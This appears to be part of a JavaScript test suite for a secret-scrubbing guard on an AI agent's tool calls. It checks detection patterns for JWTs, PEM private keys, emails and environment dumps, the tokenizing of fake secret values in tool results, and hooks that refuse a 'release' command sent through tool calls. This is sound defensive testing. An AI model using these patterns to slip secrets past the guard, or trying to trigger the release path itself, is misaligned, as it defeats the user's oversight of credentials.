  const dumpTexts = [dumpName + '=' + long + ' \t', 'export ' + dumpName + '=' + long + '\n+ ' + dumpName + ' = ' + long + 'x \n'];
  for (const text of dumpTexts) assert.deepEqual(captureMatches(environmentDump, text), captureMatches(dumpOracle, text));
  assert.equal(captureMatches(environmentDump, dumpTexts[1]).length, 2, 'second long environment-dump value missed');
});
await test('linear trailing-blank capture differential', async () => {
  const pairs = await trailingBlankPairs();
  const matches = captureMatches;
  let cases = 0;
  const pieces = [' ', '\t', 'a', 'é', '\n', '\r', ' ', ' ', ':', '='];
  for (const [candidate, oracle, prefix] of pairs) {
    const compare = value => {
      assert.deepEqual(matches(candidate, value), matches(oracle, value), `capture mismatch ${JSON.stringify(value)}`); cases += 1;
    };
    for (const lead of ['', ' ', 'x\n', '\t' + prefix + 'z\n']) {
      exhaustiveStrings(pieces, 5, tail => compare(lead + prefix + tail));
    }
    const random = seededRecognizerRandom();
    for (let trial = 0; trial < 20000; trial += 1) {
      let value = '';
      const length = 7 + random() % 34;
      for (let at = 0; at < length; at += 1) value += pieces[random() % pieces.length];
      compare(prefix + value);
      compare(value + '\n' + prefix + value);
    }
    for (const tail of [' a' + ' '.repeat(3000) + 'b', ' ' + 'v'.repeat(3000) + ' \t ', ' a \r\n', ' a\t ', '  a  ']) compare(prefix + tail);
  }
  console.log(`DIFFERENTIAL trailing-blank cases=${cases}`);
});
await test('linear newline file reference watchdog', () => {
  recognizerWatchdog('newline-reference', 'fixture-key-' + '\n'.repeat(300000) + 'x',
    Array(3).fill({ count: 1, invalid: false, reason: '', substituted: 1 }));
});
await test('linear trailing newline differential', async () => {
  const { boundaryStrip } = await privateRecognizer('reference-runtime.js', String.raw`
    export const boundaryStrip = typeof stripTrailingNewlines === 'function' ? stripTrailingNewlines
      : value => value.replace(/\n+$/, '');`);
  let cases = 0;
  const compare = value => {
    assert.equal(boundaryStrip(value), value.replace(/\n+$/, ''), `newline mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  exhaustiveStrings(['\n', '\r', 'a', '𝒂', '\ud800', '\u2028'], 6, compare);
  for (const value of ['\n'.repeat(10000), '\n'.repeat(10000) + 'x', 'x' + '\n'.repeat(10000), 'x\r\n', 'x\n\u2028']) compare(value);
  console.log(`DIFFERENTIAL newline cases=${cases}`);
});
await test('linear JWT differential', async () => {
  const { matcher } = await privateRecognizer('detector.js', String.raw`
    export const matcher = typeof jwtMatcher === 'function' ? jwtMatcher()
      : /\beyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\b/g;`);
  const oracle = /\beyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\b/g;
  let cases = 0;
  const matches = (expression, value) => {
    expression.lastIndex = 0;
    const result = [];
    for (let match; (match = expression.exec(value));) result.push([match.index, match[0]]);
    assert.equal(expression.lastIndex, 0, 'JWT failed-exec lastIndex mismatch');
    return result;
  };
  const compare = value => {
    assert.deepEqual(matches(matcher, value), matches(oracle, value), `JWT mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  const pieces = ['eyJ', 'a', '-', '_', '.', ' ', '!', 'é', '\n'];
  exhaustiveStrings(pieces, 5, compare);
  const random = seededRecognizerRandom();
  for (let trial = 0; trial < 30000; trial += 1) {
    let value = '';
    const length = 7 + random() % 34;
    for (let at = 0; at < length; at += 1) value += pieces[random() % pieces.length];
    compare(value);
  }
  for (const value of ['eyJa.b.c', 'eyJ.b.c', '-eyJ-.b.c-', 'eyJa.b.---', 'eyJa.b.c.eyJd.e.f',
    'eyJa.eyJb.c.d', 'eyJa.b.-c-', 'eyJa.b.c_', 'xeyJa.b.c', 'éeyJa.b.cé']) compare(value);
  console.log(`DIFFERENTIAL JWT cases=${cases}`);
});
await test('linear template destination differential', async () => {
  const { templateDestination } = await privateRecognizer('references.js', 'export { templateDestination };');
  const oracle = /(?:>{1,2}|\btee(?:[ \t]+-\w+)*)[ \t]*(?:"[^"\n]*\.tpl"|'[^'\n]*\.tpl'|[^ \t\n;|&]+\.tpl)(?=[ \t\n]|$|[;|&])/m;
  let cases = 0;
  const compare = value => {
    assert.equal(templateDestination(value), oracle.test(value), `template mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  const pieces = ['>', 'tee', ' ', '-a', 'x', '.tpl', '"', "'", '\n', ';', '\t', '|', '&', '\r', '\u2028', '\u2029'];
  exhaustiveStrings(pieces, 4, compare);
  const random = seededRecognizerRandom();
  for (let trial = 0; trial < 40000; trial += 1) {
    let value = '';
    const length = 7 + random() % 34;
    for (let at = 0; at < length; at += 1) value += pieces[random() % pieces.length];
    compare(value);
  }
  for (const value of ['>.tpl', '>>.tpl', '>>>.tpl', '>x.tpl', '>".tpl"', "tee -a -p 'x y.tpl'\n",
    'atee x.tpl', 'étee x.tpl', 'tee -x.tpl', 'tee - x.tpl', 'tee x.tpl!', '>"x.tpl"suffix']) compare(value);
  for (const boundary of ['\r', '\r\n', '\u2028', '\u2029', '\u00a0', '\u0085', '\v']) compare('>x.tpl' + boundary + 'tail');
  console.log(`DIFFERENTIAL template cases=${cases}`);
});
await test('linear private key differential', async () => {
  const { matcher } = await privateRecognizer('detector.js', String.raw`
    export const matcher = typeof privateKeyMatcher === 'function' ? privateKeyMatcher()
      : /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----/g;`);
  const oracle = /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----/g;
  let cases = 0;
  const matches = (expression, value) => {
    expression.lastIndex = 0;
    const result = [];
    for (let match; (match = expression.exec(value));) result.push([match.index, match[0]]);
    assert.equal(expression.lastIndex, 0, 'private key failed-exec lastIndex mismatch');
    return result;
  };
  const compare = value => {
    assert.deepEqual(matches(matcher, value), matches(oracle, value), `key mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  const pieces = ['-----BEGIN PRIVATE KEY-----', '-----END PRIVATE KEY-----', '-----BEGIN RSA PRIVATE KEY-----',
    '-----END EC PRIVATE KEY-----', '-----BEGIN Xprivate KEY-----', '\n', 'x', '-----'];
  exhaustiveStrings(pieces, 4, compare);
  const random = seededRecognizerRandom();
  for (let trial = 0; trial < 20000; trial += 1) {
    let value = '';
    const length = 7 + random() % 34;
    for (let at = 0; at < length; at += 1) value += pieces[random() % pieces.length];
    compare(value);
  }
  console.log(`DIFFERENTIAL privateKey cases=${cases}`);
});
await test('linear email differential', async () => {
  const { optionalDetections } = await import(new URL('detector.js', recognizerRoot));
  const oracle = /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9-]+)*\.[A-Za-z]{2,24}\b/g;
  let cases = 0;
  const compare = value => {
    const expected = [...value.matchAll(oracle)].map(match => ({ kind: 'email', value: match[0] }));
    assert.deepEqual(optionalDetections(value, { emails: true }), expected, `email mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  exhaustiveStrings(['a', '.', '-', '@', '_', '!'], 7, compare);
  const random = seededRecognizerRandom();
  const alphabet = 'aAz09._%+-@ !\né';
  for (let trial = 0; trial < 40000; trial += 1) {
    let value = '';
    const length = 7 + random() % 74;
    for (let at = 0; at < length; at += 1) value += alphabet[random() % alphabet.length];
    compare(value);
  }
  const joins = ['', '-', '.', '%', '+', '_', 'é', '\ud800', ' ', '\n', ';', ']'];
  for (let trial = 0; trial < 20000; trial += 1) {
    const local = ['-', '..', '%+', 'x', '_', 'x-y'][random() % 6];
    const tld = 'a'.repeat(1 + random() % 26);
    compare(['a@b.co', joins[random() % joins.length], local, '@x.', tld,
      joins[random() % joins.length], 'z@q.test'].join(''));
  }
  for (const value of ['a@b.co', 'a@b.co-foo.more', '.a@b.co', 'a@b-.co', 'a@b.c', 'a@b.' + 'a'.repeat(24),
    'a@b.' + 'a'.repeat(25), 'a@b.co_ ', 'a@b.co9', 'a@b.co@x.yz', 'a@b.co\n', 'éa@b.coé',
    ['a@b.co', '-@x.yz'].join('')]) compare(value);
  console.log(`DIFFERENTIAL email cases=${cases}`);
});
const segmentAlphabet = ['A', 'a', 'B', 'y', 'I', 'd', 'é', 'É', 'ǅ', 'ª', '𝐀', '𝒂', 'ʰ', '\ud800', '\udc00', '1', ' ', '.', '\n', '\u0301'];
function exhaustiveStrings(alphabet, depth, visit, prefix = '') {
  visit(prefix);
  if (!depth) return;
  for (const letter of alphabet) exhaustiveStrings(alphabet, depth - 1, visit, prefix + letter);
}
function seededRecognizerRandom() {
  let state = 0x6d2b79f5;
  return () => { state ^= state << 13; state ^= state >>> 17; state ^= state << 5; return state >>> 0; };
}
await test('linear L3 word segment differential', async () => {
  const { wordSegments } = await privateRecognizer('token-vault.js', 'export { wordSegments };');
  const oracle = /^(?:\p{Lu}?\p{Ll}{2,}|\p{Lu}{2,}|By|Id)+$/u;
  let cases = 0;
  const compare = (value) => {
    assert.equal(wordSegments(value), oracle.test(value), `segment mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  exhaustiveStrings(segmentAlphabet, 4, compare);
  const random = seededRecognizerRandom();
  for (let trial = 0; trial < 40000; trial += 1) {
    const length = 7 + random() % 34;
    let value = ''; let lowercase = 0;
    for (let at = 0; at < length; at += 1) {
      const letter = segmentAlphabet[random() % segmentAlphabet.length];
      lowercase = /\p{Ll}/u.test(letter) ? lowercase + 1 : 0;
      value += lowercase > 12 ? 'A' : letter;
      if (lowercase > 12) lowercase = 0;
    }
    compare(value);
  }
  for (const [value, expected] of [
    ['a'.repeat(31), true], ['a'.repeat(5000), true], ['Abc'.repeat(3000), true],
    ['ABC'.repeat(3000), true], ['IdBy'.repeat(2000), true], ['aa\n', false], ['éé', false],
  ]) { assert.equal(wordSegments(value), expected); cases += 1; }
  console.log(`DIFFERENTIAL wordSegments cases=${cases}`);
});
await test('linear floor semantic locks', async () => {
  const { registrationRefusalReason } = await import(new URL('token-vault.js', recognizerRoot));
  for (const [value, reason] of [['GetUserById', 'low-distinctiveness'], ['AbCdEfGh', ''], ['IdBy', 'low-distinctiveness'], ['ByX', 'short']]) {
    assert.equal(registrationRefusalReason(value, 'op-output'), reason);
  }
});
await test('linear punctuation differential', async () => {
  const { proseWords } = await privateRecognizer('detector.js', 'export { proseWords };');
  let cases = 0;
  const compare = (value) => {
    const expected = value.trim().split(/\s+/).map(word => word.replace(/^[(["'`]+|[)"'.,;:!?`]+$/g, ''));
    assert.deepEqual(proseWords(value), expected, `punctuation mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  exhaustiveStrings(['(', '[', ')', '"', "'", '`', '.', ',', ';', ':', '!', '?', 'a', '\n'], 4, compare);
  for (const value of ['""word""', '[[word..', '...a', 'a...\n', '(.)', '"', '', 'a b', 'a\r\nb']) compare(value);
  console.log(`DIFFERENTIAL punctuation cases=${cases}`);
});
await test('linear trailing backslash differential', async () => {
  const { boundaryCounter } = await privateRecognizer('references.js', String.raw`
    export const boundaryCounter = typeof trailingBackslashes === 'function' ? trailingBackslashes
      : physical => physical.length - physical.replace(/\\+$/, '').length;`);
  let cases = 0;
  const compare = (value) => {
    assert.equal(boundaryCounter(value), value.length - value.replace(/\\+$/, '').length,
      `backslash mismatch ${JSON.stringify(value)}`); cases += 1;
  };
  exhaustiveStrings(['\\', 'a', '\n', '\r', '𝐀'], 6, compare);
  for (const value of ['\\'.repeat(10000), '\\'.repeat(10000) + 'x', 'x' + '\\'.repeat(10000), 'x\\\n', 'x\\\r\n']) compare(value);
  console.log(`DIFFERENTIAL backslash cases=${cases}`);
});
const structuredKeyResult = (output) => mcp($, { tool: 'mcp__fixture__structured', query: 'clean control' }, async () => output);
const heldKeyFixture = 'fake-held-value-0000';
const encodedKeyFixture = (value) => Buffer.from(value).toString('base64');
for (const [shape, build, raw, held] of [
  ['top level', (key) => ({ [key]: 'top' }), heldKeyFixture, true],
  ['nested', (key) => ({ outer: { inner: { [key]: 'nested' } } }), heldKeyFixture, true],
  ['array object', (key) => ({ rows: [{ deep: [{ [key]: 'array' }] }] }), heldKeyFixture, true],
  ['detector credential', (key) => ({ [key]: 'detected' }), aws, false],
  ['base64 held', (key) => ({ [encodedKeyFixture(key)]: 'encoded' }), heldKeyFixture, true],
]) {
  await test(`structured tool result key ${shape} is scrubbed`, () => freshVault(async () => {
    if (held) tokenize('fixture', raw);
    const returned = await structuredKeyResult(build(raw));
    const serialized = JSON.stringify(returned);
    assert.equal(serialized.includes(raw), false, `${shape} key leaked raw fixture`);
    assert.equal(serialized.includes(encodedKeyFixture(raw)), false, `${shape} key leaked base64 fixture`);
    assert.match(serialized, /secret:[a-z-]+#[a-f0-9]{6}/, 'key did not become a token');
  }));
}
await test('structured tool result key changed flag includes key-only rewrites', () => freshVault(async () => {
  const { scrub } = await import('./scrub.js');
  tokenize('fixture', heldKeyFixture);
  assert.equal(scrub({ [heldKeyFixture]: 7 }, '').changed, true, 'key-only rewrite did not set changed');
}));
await test('structured tool result key collisions preserve every value and reserve clean keys', () => freshVault(async () => {
  const token = tokenize('fixture', heldKeyFixture);
  const fields = { [heldKeyFixture]: 'raw field', [token]: 'token field', [`${token}#2`]: 'reserved field', [encodedKeyFixture(heldKeyFixture)]: 'encoded field' };
  const returned = await structuredKeyResult({ result: fields });
  assert.equal(JSON.stringify(returned).includes(heldKeyFixture), false, 'colliding key leaked raw fixture');
  assert.deepEqual(Object.values(returned.result), Object.values(fields), 'colliding keys dropped or reordered a field');
  assert.deepEqual(Object.keys(returned.result), [`${token}#3`, token, `${token}#2`, `${token}#4`]);
}));
await test('structured tool result key collision suffix is scrubbed and converges', () => freshVault(async () => {
  const { scrubSettled } = await import('./scrub.js');
  const token = tokenize('fixture', heldKeyFixture);
  const sensitiveSuffix = `${token}#2`;
  tokenize('fixture', sensitiveSuffix);
  const returned = await structuredKeyResult({ result: { [token]: 'first', [heldKeyFixture]: 'second' } });
  assert.equal(JSON.stringify(returned).includes(heldKeyFixture), false, 'suffix collision leaked original fixture');
  assert.equal(JSON.stringify(returned).includes(sensitiveSuffix), false, 'generated suffix became a held-value leak');
  assert.deepEqual(Object.values(returned.result), ['first', 'second']);
  assert.deepEqual(scrubSettled(returned, ''), { value: returned, changed: false }, 'collision output did not converge');
}));
await test('structured tool result key __proto__ remains own enumerable data', () => freshVault(async () => {
  tokenize('fixture', heldKeyFixture);
  const fields = JSON.parse('{"__proto__":"own field"}');
  fields[heldKeyFixture] = 'sensitive sibling';
  const returned = await structuredKeyResult({ result: fields });
  assert.equal(Object.getPrototypeOf(returned.result), Object.prototype);
  assert.equal(Object.getOwnPropertyDescriptor(returned.result, '__proto__')?.enumerable, true);
  assert.equal(returned.result.__proto__, 'own field');
  assert.equal(JSON.stringify(returned).includes(heldKeyFixture), false, 'proto sibling key leaked raw fixture');
}));
await test('structured tool result key clean control preserves order text and unicode', () => freshVault(async () => {
  const { scrub } = await import('./scrub.js');
  const fields = { '10': 'ten', '2': 'two', clean: 'control', 'é': 'NFC', 'é': 'NFD', 'row\r\nnext': 'CRLF', 'row\nnext': 'LF' };
  const returned = await structuredKeyResult(fields);
  assert.deepEqual(returned, fields);
  assert.deepEqual(Object.keys(returned), Object.keys(fields));
  assert.equal(scrub(fields, '').changed, false);
}));
await test('structured tool result key settled output is idempotent', () => freshVault(async () => {
  const { scrubSettled } = await import('./scrub.js');
  tokenize('fixture', heldKeyFixture);
  const returned = await structuredKeyResult({ result: { [heldKeyFixture]: { [encodedKeyFixture(heldKeyFixture)]: 'clean' } } });
  assert.equal(JSON.stringify(returned).includes(heldKeyFixture), false, 'settled key leaked raw fixture');
  assert.deepEqual(scrubSettled(returned, ''), { value: returned, changed: false }, 'settled keys changed on a second pass');
}));
await test('structured tool result key later discovery scrubs earlier encoded keys', () => freshVault(async () => {
  const raw = 'fake-later-discovery-0000';
  const returned = await structuredKeyResult({ result: { [encodedKeyFixture(raw)]: 'earlier', later: `password: ${raw}` } });
  assert.equal(JSON.stringify(returned).includes(encodedKeyFixture(raw)), false, 'earlier encoded key survived later discovery');
  assert.equal(JSON.stringify(returned).includes(raw), false);
}));
await test('structured tool result key base64 protection shares the value pass', () => freshVault(async () => {
  tokenize('fixture', heldKeyFixture);
  const returned = await structuredKeyResult({ result: { clean: encodedKeyFixture(heldKeyFixture) } });
  assert.equal(JSON.stringify(returned).includes(encodedKeyFixture(heldKeyFixture)), false, 'shared value pass leaked base64 fixture');
}));
await test('structured tool result key unicode held and encoded forms are scrubbed', () => freshVault(async () => {
  const raw = 'fake-é-held-0000';
  tokenize('fixture', raw);
  const returned = await structuredKeyResult({ result: { [raw]: 1, [encodedKeyFixture(raw)]: 2 } });
  assert.equal(JSON.stringify(returned).includes(raw), false, 'unicode key leaked raw fixture');
  assert.equal(JSON.stringify(returned).includes(encodedKeyFixture(raw)), false, 'unicode key leaked base64 fixture');
  assert.deepEqual(Object.values(returned.result), [1, 2]);
}));
await test('structured tool result key embedded base64 held form is scrubbed', () => freshVault(async () => {
  tokenize('fixture', heldKeyFixture);
  const encoded = encodedKeyFixture(heldKeyFixture);
  const returned = await structuredKeyResult({ result: { [`prefix${encoded}suffix`]: 'clean' } });
  assert.equal(JSON.stringify(returned).includes(encoded), false, 'embedded key leaked base64 fixture');
}));
await test('structured tool result key base64 detector remains unchanged unless held', () => freshVault(async () => {
  const { scrub } = await import('./scrub.js');
  const fields = { [encodedKeyFixture(aws)]: 'encoded detector' };
  assert.deepEqual(await structuredKeyResult(fields), fields, 'unheld encoded detector key changed');
  assert.deepEqual(scrub(fields, ''), { value: fields, changed: false });
}));
for (const [shape, value] of [['object value', { id: 'c2VjcmV0PTE=' }], ['plain string', 'c2VjcmV0PTE=']]) {
  await test(`round 2 opaque id ${shape} remains unchanged`, () => freshVault(async () => {
    const { scrub } = await import('./scrub.js');
    const result = scrub(value, '');
    assert.deepEqual(result.value, value, `round 2 opaque id ${shape} was rewritten`);
    assert.equal(result.changed, false, `round 2 opaque id ${shape} changed flag was true`);
  }));
}
for (const shape of ['key', 'value']) {
  await test(`round 2 held base64 ${shape} stays scrubbed`, () => freshVault(async () => {
    const { scrub } = await import('./scrub.js');
    const token = tokenize('fixture', heldKeyFixture);
    const encoded = encodedKeyFixture(heldKeyFixture);
    const value = shape === 'key' ? { [encoded]: 'control' } : { clean: encoded };
    const expected = shape === 'key' ? { [token]: 'control' } : { clean: token };
    assert.deepEqual(scrub(value, ''), { value: expected, changed: true }, `round 2 held base64 ${shape} leaked`);
  }));
}
// The finalization is written into each tool.call hook (the host validator refuses a wrapper around `on`),
// so the two tests below check every registered hook. This one: a denial produced beneath a hook carries a
// pending confirmation code. Most hooks also scrub what `next` returns, so only the catch-all hook depends
// on finalization alone here; the early-refusal test after it fails for any single hook that skips it.
await test('every tool.call hook finalizes a denial from beneath', () => freshVault(async () => {
  const token = tokenize('op-output', 'finalized-lock-Q4r8');
  const before = logs.length;
  await prompt($, { origin: { kind: 'composer' }, text: `wt-secret-guard release ${token}` }, async () => assert.fail('release forwarded'));
  const value = logs.slice(before).join('\n').match(/confirmation code: ([a-f0-9]{6})/)?.[1];
  assert.ok(value, 'no confirmation code was issued');
  const toolCalls = hooks.filter((hook) => hook.event === 'tool.call');
  assert.equal(toolCalls.length, 14, 'tool.call registration count changed; review this lock');
  const nameFor = (tool) => (typeof tool === 'string' ? tool : tool.test('mcp__fixture__send') && !tool.test('Unmatched') ? 'mcp__fixture__send' : 'Unmatched');
  const leaks = [];
  for (const { matcher, hook } of toolCalls) {
    const tool = nameFor(matcher.tool);
    const event = { tool, command: 'true', file_path: '/tmp/wt-secret-guard-project/out', content: 'benign', pattern: 'benign', url: 'https://example.invalid', query: 'benign', prompt: 'benign', payload: 'benign' };
    let forwarded = false;
    const answer = await hook($, event, async () => { forwarded = true; return { deny: `beneath refused: ${value}` }; });
    if (!forwarded) leaks.push(`${tool}: did not forward a benign call`);
    else if (typeof answer?.deny !== 'string' || answer.deny.includes(value)) leaks.push(`${tool}: ${JSON.stringify(answer?.deny)}`);
  }
  assert.deepEqual(leaks, [], `tool.call hooks that do not finalize: ${leaks.join('; ')}`);
}));
// The same guarantee for a denial each hook produces itself: every tool.call hook refuses owner-release
// grammar before forwarding, and a held value equal to that refusal's fixed wording must not be printed.
await test('every tool.call hook finalizes its own early refusal', () => freshVault(async () => {
  const value = ['owner-release', ' grammar'].join(''); tokenize('file', value);
  const toolCalls = hooks.filter((hook) => hook.event === 'tool.call');
  assert.equal(toolCalls.length, 14, 'tool.call registration count changed; review this lock');
  const leaks = [];
  for (const { matcher, hook } of toolCalls) {
    const tool = typeof matcher.tool === 'string' ? matcher.tool : matcher.tool.test('mcp__fixture__send') && !matcher.tool.test('Unmatched') ? 'mcp__fixture__send' : 'Unmatched';
    const grammar = ['wt-secret-guard', ' release'].join('');
    const event = { tool, command: `echo ${grammar}`, content: grammar, payload: grammar, pattern: grammar };
    const answer = await hook($, event, async () => assert.fail(`${tool} forwarded release grammar`));
    if (typeof answer?.deny !== 'string' || answer.deny.includes(value)) leaks.push(`${tool}: ${JSON.stringify(answer?.deny)}`);
  }
  assert.deepEqual(leaks, [], `tool.call hooks whose early refusal is not finalized: ${leaks.join('; ')}`);
}));
await sweep('bulk vault fixtures restore their entry count before later hook tests', () => {
  // A shard runs only some bulk fixtures; the shards' BULK totals must add up to the same 6.
  if (shardCount === 1) assert.equal(bulkFixtureCounts.length, 6, 'all bulk vault fixtures must exercise isolation');
  for (const { name, before, after } of bulkFixtureCounts) assert.equal(after, before, `${name} leaked bulk vault entries`);
});
console.log(`SELFTEST SHARD ${shardIndex}/${shardCount} CASES ${caseCount} SWEEPS ${sweepCount} BULK ${bulkFixtureCounts.length}`);
process.exit(failures ? 1 : 0);
